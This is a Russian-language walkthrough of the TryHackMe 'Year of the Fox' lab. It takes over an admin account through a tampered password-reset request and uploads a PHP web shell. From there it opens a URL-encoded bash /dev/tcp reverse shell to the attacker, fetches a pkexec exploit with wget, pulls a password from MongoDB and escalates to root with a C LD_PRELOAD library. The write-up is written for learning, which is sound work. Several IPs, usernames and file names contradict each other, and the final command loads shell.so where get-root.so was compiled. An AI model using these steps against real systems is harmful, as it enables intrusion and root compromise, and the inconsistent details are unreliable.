# [TryHackMe](https://tryhackme.com): [Year of the Fox](https://tryhackme.com/room/yotf)

**Дата: 29.11.26**

### Сложность: Medium

**Мой IP: 192.168.130.244**

**IP Цели: 10.112.180.19**

### **Лаборатория: TryHackMe, все действия легитимны**

### Цель - получить два флага. Первый флаг пользователя и второй флаг root

**Инструменты: напишу**

Итак, начинаем как обычно - с `nmap`-а, сейчас мы просканируем все порты:

```bash
sudo nmap -T4 --min-rate 20000 10.112.180.19 -p-
```

![nmap results 1](imagegs/nmap-results-1.jpg)

И первое сканирование нам показало 8 портов, теперь давайте просканируем каждый из них:

```bash
sudo nmap -sC -sV -p 22,80,10215,14488,29187,45259,46728,61014 10.112.189.19
```

![nmap results 2](images/nmap-results-2.jpg)

Теперь, мы видим более подробную картину, но всё ещё не полную. Давайте запустим `gobuster`, чтобы получить больше информации о страницах сайта. Так как сайт на `Apache`, мы будем искать не только папки, но ещё и файл расширений `.txt`, `.html` и `.php`:

```bash
gobuster -u http://10.112.180.19 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```

![gobuster results](images/gobuster-results.jpg)

Итак, `gobuster` нашёл три интересные нам страницы - `phpMyAdmin`, `v2` и `assets`. В `assets` ничего интересного мне найти не удалось, но вот в `v2`:

![v2 screenshot](images/v2-screen.jpg)

Тут была форма, где мы должны ввести логин и пароль для входа. Тут можно зарегистрировать аккаунт, поэтому давайте создадим аккаунт с никнеймом `test`

![index screenshot](images/index-screen.jpg)

Отлично, нам удалось создать аккаунт `test`. Теперь мы находимся на главной странице

![load avatar](images/load-avatar.jpg)

Немного посмотрев что на странице, я наткнулся на то, что в профиле можно загрузить себе аватарку, но как гласит текст снизу, это может сделать только админ

Меня привлекла кнопочка `ResetUser`, и я решил перейти туда

![reset user](images/reset-user.jpg)

Отлично, тут можно сбросить пароль. Нужно лишь два раза написать новый, но посмотрим чуть выше - поле `username`, которое никаким образом нельзя поменять

Теперь вспомним про то, что в системе есть `admin`, пользователь, который может загружать аватарки. Давайте подумаем

Мы можем запустить `burpsuite`, чтобы попытаться поменять поле на `admin@sky.thm`

А так как функция загрузки аватара доступна исключительно администраторам, не сложно догадаться, что вряд ли там стоит какая нибудь сложная защита, и есть ли защита там вообще. Давайте в первую очередь запустим `burpsuite`:

```bash
burpsuite
```

Теперь, после того как мы перехватили `POST` запрос прямо в `burpsuite`, давайте перенаправим его в `repeater`, чтобы там экспериментировать с ним там

![reset pass in burpsuite](images/reset-pass-in-burpsuite.jpg)

Отлично, и теперь давайте поменяем `test@gmaill.com` на `admin@sky.thm`. Почему `admin@sky.thm`? А потому что именно ему разрешено загружать аватарки

![change password](images/change-password.jpg)

Отлично, и теперь, попытаемся зайти на аккаунт с паролем 12341234

![correct login](images/correct-login.jpg)

Супер! У нас получилось зайти, теперь давайте попытаемся загрузить вместо аватарки веб-шелл. Во время анализа кода, я заметил, что аватарка сохраняется по пути `/v2/profileimages/веб-шелл`, поэтому давайте правильно сформулируем запрос, но для начала на нашей kali откроем 4444-йы порт:

```bash
nc -lvnp 4444
```

Супер, а теперь давайте правильно сформулируем `URL` запрос, чтобы подключится к нашей kali:

```bash
http://10.112.180.19/v2/profileimages/shell.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.166.222%2F4444%200%3E%261%27
```

И теперь у нас появился `reverse-shell`. Первым делом давайте получим `TTY`:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![netcat results](images/netcat-results.jpg)

А теперь переместимся в `home`, чтобы узнать какие пользователи сейчас есть в системе:

```bash
cd /home
```

```bash
ls -la
```

И из пользователей у нас есть `webdelevoper`, давайте прочитаем теперь `user` флаг:

```bash
cat /home/webdelevoper/user.txt
```

Супер, теперь у нас есть один из двух флагов. Давайте теперь искать способ повысить привилегии, начнём с поиска нестандартный `SUID` битов:

```bash
find / -type f -perm -04000 -ls 2>/dev/null
```

![find results](images/find-results.jpg)

И сразу в гласа бросается файл `/usr/bin/pkexec`, давайте сейчас посмотрим его версию:

```bash
/usr/bin/pkexec --version
```

![version screenshot](images/version-screen.jpg)

И.. да! Версия `pkexec` это 0.105, которая **Уязвима к [CVE-2021-4034](https://nvd.nist.gov/vuln/detail/cve-2021-4034)**

Теперь давайте скачаем `CVE-2021-4034.py` прямо к себе на kali, а потом запустим `python` сервер откуда скачаем `CVE-2021-4034` прямо на цель

После того как мы скачали `python` скрипт на kali, пришло время запустить сервер, запускаем его в папке, где скачан сам скрипт:

```bash
cd ~
```

```bash
python3 -m http.server 8000
```

И теперь на машинке цели скачиваем файл, но сначала перемещаемся в `/tmp`:

```bash
cd /tmp
```

А теперь скачиваем скрипт:

```bash
wget 192.168.130.244:8000/CVE-2021-4034.py
```

Даём права на запуск:

```bash
chmod +x /tmp/CVE-2021-4034.py
```

И.. запускаем:

```bash
/tmp/CVE-2021-4034.py
```

Но нам не удаётся. Что же.. видимо это пропатченная версия, поэтому давайте дальше искать

Во время полного анализа системы, внутри `/home/web/development` был найден файл `.sudo_as_admin_successful`, который указывал на то, что у пользователя `development` есть права `sudo`, и он пользовался `MySQL`. Давайте быстро проверим это:

```bash
getent passwd
```

![getent passwd results](images/getent-passwd-results.jpg)

И это даёт нам много информации. В системе сейчас запущен `mysql`, `mongodb` и установлен `lxd` *(Третий нам может понадобится в будущем)*. 

Давайте сначала обследуем `mongo`. Для начала пишем в терминал:

```bash
mongo
```

Теперь пишем:

```
show dbs
```

Чтобы увидеть список доступных баз данных.

![show dbs results](images/show-dbs-results.jpg)

И давайте используем `backup`:

```bash
use backup
```

Теперь использую вторую команду для вывода списка таблиц в базе данных:

```bash
show collections;
```

![show collections results](images/show-collections-results.jpg)

А теперь вводим команду, чтобы посмотреть содержимое таблицы `user`:

```bash
db.user.find()
```

иии.. БУМ! Мы нашли пароль! Теперь, мы нажимаем `Ctrl-C`, и заходим через 22-ой порт:

```bash
ssh webdeveloper@10.112.180.19
```

Вводим пароль, и теперь мы в системе под пользователем `developer`!

![whoami results](images/whoami-results.jpg)

Отлично! Теперь, давайте проверим права `sudo` и пользователя `developer`:

```bash
sudo -l
```

![sudo l results](images/sudo-l-results.jpg)

И мы можем использовать только какой-то `/usr/bin/sky_backup_utility`, но если посмотреть глубже..

У нас есть доступ к `LD_PRELOAD`. `LD_PRELOAD` - это функция, позволяющая любой программе использовать разделяемые библиотеки

Нам нужно использовать простой код на `C`, который позволит нам запустить командную строку от `root`:

```C
#include <stdio.h> 
#include <sys/types.h> 
#include <stdlib.h>
void _init() { 
unsetenv("LD_PRELOAD"); 
setgid(0); 
setuid(0); 
system("/bin/bash"); 
}
```

**Credit to [Candidate14](https://tryhackme.com/p/Candidate14)**

Теперь мы можем сохранить код с расширением `.c`, а назовём его.. например `get-root.c`. Давайте создадим файл:

Если не находитесь в `/tmp`, переместитесь туда:

```bash
cd /tmp
```

И теперь создаём файл:

```bash
cat << 'EOF' > get-root.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
EOF
```

Компилируем файл:

```bash
gcc -fPIC -shared -o get-root.so get-root.c -nostartfiles
```

А теперь меняем параметр `LD_PRELOAD`:

```bash
sudo LD_PRELOAD=/home/webdeveloper/shell.so sky_backup_utility
```

